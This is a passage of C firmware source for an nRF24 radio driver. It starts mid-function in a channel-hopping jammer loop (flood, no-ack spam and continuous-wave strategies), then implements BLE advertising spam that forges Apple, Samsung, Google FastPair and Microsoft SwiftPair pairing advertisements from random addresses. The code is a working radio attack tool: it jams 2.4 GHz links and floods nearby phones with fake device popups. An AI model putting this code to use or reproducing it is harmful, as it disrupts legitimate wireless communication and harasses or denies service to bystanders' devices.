    const bool use_micros = (dev->micros != NULL);
    const uint32_t start = use_micros ? dev->micros(dev->ctx) : 0u;
    uint32_t spent_est = 0u;
    uint32_t done = 0u;
    const bool random_hop = (dev->cfg.random_hop && dev->channel_count > 1u);

    do {
        uint8_t ch;
        if (random_hop) {
            ch = dev->channels[nr_rng_next(dev) % dev->channel_count];
        } else {
            /* start() already parked the radio on channels[0], so a step
             * advances to the next channel before hopping. */
            dev->ch_index = (dev->ch_index + 1u) % dev->channel_count;
            if (dev->ch_index == 0u && dev->channel_count > 1u) {
                dev->sweeps++;
            }
            ch = dev->channels[dev->ch_index];
        }
        dev->current_channel = ch;

        switch (dev->strategy) {
        case TRIADA_NRF_STRAT_FLOOD:
            nr_jam_flood_hop(dev, ch);
            break;
        case TRIADA_NRF_STRAT_NOACK_SPAM:
            nr_jam_noack_hop(dev, ch);
            break;
        case TRIADA_NRF_STRAT_CW:
        case TRIADA_NRF_STRAT_CW_REUSE:
        default:
            nr_jam_cw_hop(dev, ch);
            break;
        }

        dev->hops++;
        done++;

        if (done >= NR_STEP_HOP_CAP) {
            break;
        }
        if (use_micros) {
            if ((dev->micros(dev->ctx) - start) >= budget_us) {
                break;
            }
        } else {
            spent_est += nr_hop_cost_us(dev);
            if (spent_est >= budget_us) {
                break;
            }
        }
    } while (1);
}

void triada_nrf_jam_stop(triada_nrf24_t* dev) {
    if (dev == NULL) {
        return;
    }
    if (dev->spi_txrx != NULL) {
        nr_radio_stop(dev);
    }
    dev->jamming = false;
}

uint32_t triada_nrf_jam_hops(const triada_nrf24_t* dev) {
    return (dev != NULL) ? dev->hops : 0u;
}

uint8_t triada_nrf_jam_current_channel(const triada_nrf24_t* dev) {
    return (dev != NULL) ? dev->current_channel : 0u;
}

uint32_t triada_nrf_jam_sweeps(const triada_nrf24_t* dev) {
    return (dev != NULL) ? dev->sweeps : 0u;
}

triada_nrf_jam_strategy_t triada_nrf_jam_strategy(const triada_nrf24_t* dev) {
    return (dev != NULL) ? dev->strategy : TRIADA_NRF_STRAT_AUTO;
}

/* ==================================================================== */
/* BLE advertising spam through the nRF24                               */
/* ==================================================================== */

/* BLE advertising access address 0x8E89BED6, over the air LSB first. */
static const uint8_t NR_BLE_AA[NR_BLE_AA_LEN] = {0xD6u, 0xBEu, 0x89u, 0x8Eu};
static const uint8_t NR_BLE_ADV_CH[NR_BLE_ADV_CHS] = {2u, 26u, 80u};

/* Payload rotation tables (from the Momentum ble_spam payload set). */

static const uint16_t NR_SPAM_APPLE_IDS[15] = {
    0x0220u, /* AirPods */
    0x0F20u, /* AirPods 2nd Gen */
    0x1320u, /* AirPods 3rd Gen */
    0x1420u, /* AirPods Pro 2nd Gen */
    0x0E20u, /* AirPods Pro */
    0x0A20u, /* AirPods Max */
    0x0055u, /* AirTag */
    0x0C20u, /* Beats Solo Pro */
    0x1120u, /* Beats Studio Buds */
    0x0520u, /* Beats X */
    0x1020u, /* Beats Flex */
    0x0920u, /* Beats Studio 3 */
    0x1720u, /* Beats Studio Pro */
    0x1220u, /* Beats Fit Pro */
    0x1620u, /* Beats Studio Buds+ */
};

static const uint8_t NR_SPAM_SAMSUNG_MODELS[26] = {
    0x1Au, /* Fallback Watch */
    0x01u, 0x02u, 0x03u, 0x04u, 0x05u, 0x06u, 0x07u, 0x08u, 0x09u, 0x0Au, 0x0Bu,
    0x0Cu, 0x11u, 0x12u, 0x13u, 0x14u, 0x15u, 0x16u, 0x17u, 0x18u, 0x1Bu, 0x1Cu,
    0x1Du, 0x1Eu, 0x20u,
};

static const uint32_t NR_SPAM_GOOGLE_MODELS[16] = {
    0x72EF8Du, 0x0E30C3u, 0x00000Du, 0x000007u, 0x000008u, 0x000009u, 0x00000Bu,
    0x000048u, 0x000049u, 0x003B41u, 0x008F7Du, 0x7C6CDBu, 0x005EF9u, 0xDAE096u,
    0xA83C10u, 0x9B7339u,
};

/* Short names only: AdvData must fit 24 bytes (2-byte header + 6-byte AdvA +
 * AdvData must fit the 32-byte nRF24 FIFO). */
static const char* const NR_SPAM_MS_NAMES[16] = {
    "DLL Missing",       "Free VPN",         "Virus.exe",      "Smart Fridge",
    "Google Eye",        "Apple iPot",       "Cyber Sock",     "RoboVac 3000",
    "USB Breadbox",      "Bluetooth Fork",   "Meme Dispenser", "Quantum Toaster",
    "Pirated Windows",   "Smart Light Bulb", "Keyboard for Cats", "Wi-Fi Toothbrush",
};

/* Apple Continuity ProximityPair device popup (Marauder compact layout,
 * 21 bytes): 14 FF 4C 00 07 0F 00 ID HI LO AC 90 85 75 94 65 R5 00. */
static size_t nr_spam_adv_apple(triada_nrf24_t* dev, uint8_t* adv) {
    const uint16_t id = NR_SPAM_APPLE_IDS[dev->spam_counter %
                                          (uint16_t)(sizeof(NR_SPAM_APPLE_IDS) /
                                                     sizeof(NR_SPAM_APPLE_IDS[0]))];
    size_t i = 0u;
    adv[i++] = 0x14u;
    adv[i++] = 0xFFu;
    adv[i++] = 0x4Cu;
    adv[i++] = 0x00u;
    adv[i++] = 0x07u; /* Continuity: ProximityPair */
    adv[i++] = 0x0Fu; /* payload size 15 */
    adv[i++] = 0x00u;
    adv[i++] = (uint8_t)(id >> 8);
    adv[i++] = (uint8_t)(id & 0xFFu);
    adv[i++] = 0xACu;
    adv[i++] = 0x90u;
    adv[i++] = 0x85u;
    adv[i++] = 0x75u;
    adv[i++] = 0x94u;
    adv[i++] = 0x65u;
    nr_fill_random(dev, &adv[i], 5u);
    i += 5u;
    adv[i++] = 0x00u;
    return i; /* 21 */
}

/* Samsung Easy Setup watch (Marauder layout, 15 bytes). */
static size_t nr_spam_adv_samsung(triada_nrf24_t* dev, uint8_t* adv) {
    const uint8_t model = NR_SPAM_SAMSUNG_MODELS[dev->spam_counter %
                                                 (uint16_t)(sizeof(NR_SPAM_SAMSUNG_MODELS) /
                                                            sizeof(NR_SPAM_SAMSUNG_MODELS[0]))];
    size_t i = 0u;
    adv[i++] = 0x0Eu;
    adv[i++] = 0xFFu;
    adv[i++] = 0x75u;
    adv[i++] = 0x00u;
    adv[i++] = 0x01u;
    adv[i++] = 0x00u;
    adv[i++] = 0x02u;
    adv[i++] = 0x00u;
    adv[i++] = 0x01u;
    adv[i++] = 0x01u;
    adv[i++] = 0xFFu;
    adv[i++] = 0x00u;
    adv[i++] = 0x00u;
    adv[i++] = 0x43u;
    adv[i++] = model;
    return i; /* 15 */
}

/* Google FastPair (Marauder layout, 14 bytes). */
static size_t nr_spam_adv_google(triada_nrf24_t* dev, uint8_t* adv) {
    const uint32_t model =
        NR_SPAM_GOOGLE_MODELS[dev->spam_counter %
                              (uint16_t)(sizeof(NR_SPAM_GOOGLE_MODELS) /
                                         sizeof(NR_SPAM_GOOGLE_MODELS[0]))];
    size_t i = 0u;
    adv[i++] = 0x03u;
    adv[i++] = 0x03u;
    adv[i++] = 0x2Cu;
    adv[i++] = 0xFEu; /* service UUID 0xFE2C */
    adv[i++] = 0x06u;
    adv[i++] = 0x16u;
    adv[i++] = 0x2Cu;
    adv[i++] = 0xFEu;
    adv[i++] = (uint8_t)((model >> 16) & 0xFFu);
    adv[i++] = (uint8_t)((model >> 8) & 0xFFu);
    adv[i++] = (uint8_t)(model & 0xFFu);
    adv[i++] = 0x02u;
    adv[i++] = 0x0Au; /* TX power level */
    adv[i++] = (uint8_t)((int)(nr_rng_next(dev) % 120u) - 100);
    return i; /* 14 */
}

/* Microsoft SwiftPair with a rotating device name (<= 24-byte AdvData). */
static size_t nr_spam_adv_microsoft(triada_nrf24_t* dev, uint8_t* adv) {
    const char* name =
        NR_SPAM_MS_NAMES[dev->spam_counter %
                         (uint16_t)(sizeof(NR_SPAM_MS_NAMES) / sizeof(NR_SPAM_MS_NAMES[0]))];
    size_t name_len = strlen(name);
    if (name_len > 17u) {
        name_len = 17u;
    }
    size_t i = 0u;
    adv[i++] = (uint8_t)(6u + name_len); /* AD length */
    adv[i++] = 0xFFu;                    /* manufacturer specific */
    adv[i++] = 0x06u;
    adv[i++] = 0x00u; /* Microsoft company ID 0x0006 LE */
    adv[i++] = 0x03u;
    adv[i++] = 0x00u;
    adv[i++] = 0x80u; /* SwiftPair beacon + normal flag */
    memcpy(&adv[i], name, name_len);
    i += name_len;
    return i; /* 7 + name_len <= 24 */
}

/* RANDOM: random vendor each packet with randomized fields. */
static size_t nr_spam_adv_random(triada_nrf24_t* dev, uint8_t* adv) {
    switch (nr_rng_next(dev) % 4u) {
    case 0u:
        return nr_spam_adv_apple(dev, adv);
    case 1u:
        return nr_spam_adv_samsung(dev, adv);
    case 2u:
        return nr_spam_adv_google(dev, adv);
    default:
        return nr_spam_adv_microsoft(dev, adv);
    }
}

/* Build the full nRF24 payload: BLE ADV header + AdvA + AdvData.
 * pay[0] = 0x42: PDU type ADV_NONCONN_IND (0x02) | TxAdd=1 (random address).
 * pay[1] = BLE PDU length = 6 (AdvA) + AdvData length.
 * AdvA = static random-looking address; the top-two-bits marker (0xC0..0xFF)
 * goes into the last transmitted byte (BLE sends addresses LSB first).
 * Returns the payload length (<= 32). */
static size_t nr_spam_build_payload(triada_nrf24_t* dev, uint8_t* pay) {
    uint8_t adv[NR_BLE_PDU_MAX_LEN];
    size_t alen;
    switch (dev->spam_mode) {
    case TRIADA_NRF_BLESPAM_APPLE:
        alen = nr_spam_adv_apple(dev, adv);
        break;
    case TRIADA_NRF_BLESPAM_SAMSUNG:
        alen = nr_spam_adv_samsung(dev, adv);
        break;
    case TRIADA_NRF_BLESPAM_GOOGLE:
        alen = nr_spam_adv_google(dev, adv);
        break;
    case TRIADA_NRF_BLESPAM_MICROSOFT:
        alen = nr_spam_adv_microsoft(dev, adv);
        break;
    case TRIADA_NRF_BLESPAM_RANDOM:
    default:
        alen = nr_spam_adv_random(dev, adv);
        break;
    }
    if (alen > 24u) {
        alen = 24u;
    }
    pay[0] = 0x42u;
    pay[1] = (uint8_t)(6u + alen);
    for (size_t i = 0u; i < 5u; i++) {
        pay[2u + i] = (uint8_t)(nr_rng_next(dev) >> 16);
    }
    pay[7u] = (uint8_t)(0xC0u | (nr_rng_next(dev) & 0x3Fu)); /* static random AdvA MSB */
    memcpy(&pay[8u], adv, alen);
    return 8u + alen;
}

bool triada_nrf_blespam_start(triada_nrf24_t* dev, triada_nrf_blespam_mode_t mode) {
    if (dev == NULL || dev->spi_txrx == NULL) {
        return false;
    }
    if ((unsigned)mode >= (unsigned)TRIADA_NRF_BLESPAM_MODE_COUNT) {
        mode = TRIADA_NRF_BLESPAM_APPLE;
    }
    dev->spam_mode = mode;
    dev->jamming = false;

    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_DYNPD, 0x3Fu)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_FEATURE, 0x05u)) { /* EN_DPL | EN_DYN_ACK */
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_TX)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_RX)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_SETUP_AW, 0x02u)) { /* 4-byte address */
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_TX_ADDR, NR_BLE_AA, NR_BLE_AA_LEN)) {
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_RX_ADDR_P0, NR_BLE_AA, NR_BLE_AA_LEN)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, NR_BLE_ADV_CH[0])) {
        return false;
    }
    /* 1 Mbps (BLE), PA max. */
    if (!nr_wr_reg(dev, NR_REG_RF_SETUP, nr_rf_setup(0u, 3u, false, false))) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP)) {
        return false;
    }
    nr_ce(dev, true);

    dev->spam_ch_idx = 0u;
    dev->spam_counter = 0u;
    nr_rng_seed(dev);
    dev->spamming = true;
    return true;
}

void triada_nrf_blespam_step(triada_nrf24_t* dev, uint32_t budget_us) {
    if (dev == NULL || !dev->spamming || dev->spi_txrx == NULL) {
        return;
    }

    const bool use_micros = (dev->micros != NULL);
    const uint32_t start = use_micros ? dev->micros(dev->ctx) : 0u;
    uint32_t spent_est = 0u;
    uint32_t done = 0u;
    unsigned guard = 0u;
    uint8_t pay[32];

    do {
        const uint8_t ch = NR_BLE_ADV_CH[dev->spam_ch_idx];
        dev->spam_ch_idx = (uint8_t)((dev->spam_ch_idx + 1u) % NR_BLE_ADV_CHS);
        dev->current_channel = ch;

        const size_t plen = nr_spam_build_payload(dev, pay);
        (void)nr_wr_reg(dev, NR_REG_RF_CH, ch);
        while ((nr_rd_reg(dev, NR_REG_FIFO_STATUS) & NR_FIFO_TX_FULL) != 0u) {
            /* One ~29-byte frame at 1 Mbps takes ~250 us of airtime. */
            nr_wait_us(dev, 260u);
            if (++guard > 64u) {
                break;
            }
        }
        (void)nr_wr_payload(dev, NR_CMD_W_TX_PAYLOAD_NOACK, pay, plen);
        dev->spam_counter++;
        done++;

        if (done >= NR_STEP_HOP_CAP) {
            break;
        }
        if (use_micros) {
            if ((dev->micros(dev->ctx) - start) >= budget_us) {
                break;
            }
        } else {
            /* On-air estimate at 1 Mbps: preamble + address + payload,
             * plus SPI overhead. */
            spent_est += 60u + (uint32_t)plen * 8u;
            if (spent_est >= budget_us) {
                break;
            }
        }
    } while (1);
}

void triada_nrf_blespam_stop(triada_nrf24_t* dev) {
    if (dev == NULL) {
        return;
    }
    if (dev->spi_txrx != NULL) {
        nr_radio_stop(dev);
    }
    dev->spamming = false;
}

const char* triada_nrf_blespam_mode_name(triada_nrf_blespam_mode_t mode) {
    switch (mode) {
    case TRIADA_NRF_BLESPAM_APPLE:
        return "APPLE";
    case TRIADA_NRF_BLESPAM_SAMSUNG:
        return "SAMSUNG";
    case TRIADA_NRF_BLESPAM_GOOGLE:
        return "GOOGLE";
    case TRIADA_NRF_BLESPAM_MICROSOFT:
        return "MICROSOFT";
    case TRIADA_NRF_BLESPAM_RANDOM:
        return "RANDOM";
    default:
        return "?";
    }
}
